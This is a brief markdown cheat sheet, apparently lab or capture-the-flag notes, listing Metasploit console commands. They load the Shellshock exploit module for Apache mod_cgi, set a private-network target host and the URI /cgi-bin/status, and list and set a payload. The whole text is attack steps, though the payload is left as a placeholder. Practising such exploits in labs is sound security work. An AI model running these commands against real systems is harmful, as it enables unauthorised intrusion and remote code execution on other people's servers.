## Metasploit Usage

* Start metasploit: `sudo msfconsole`
* Use cupcake exploit: `use exploit/multi/http/apache_mod_cgi_bash_env_exec`
* Show options: `options`
* Set host: `set RHOST 10.0.5.23`
* Set target uri: `set TARGETURI /cgi-bin/status`

#### Payloads:
* Show payloads: `show payloads`
* Set payload: `set payload PAYLOAD`
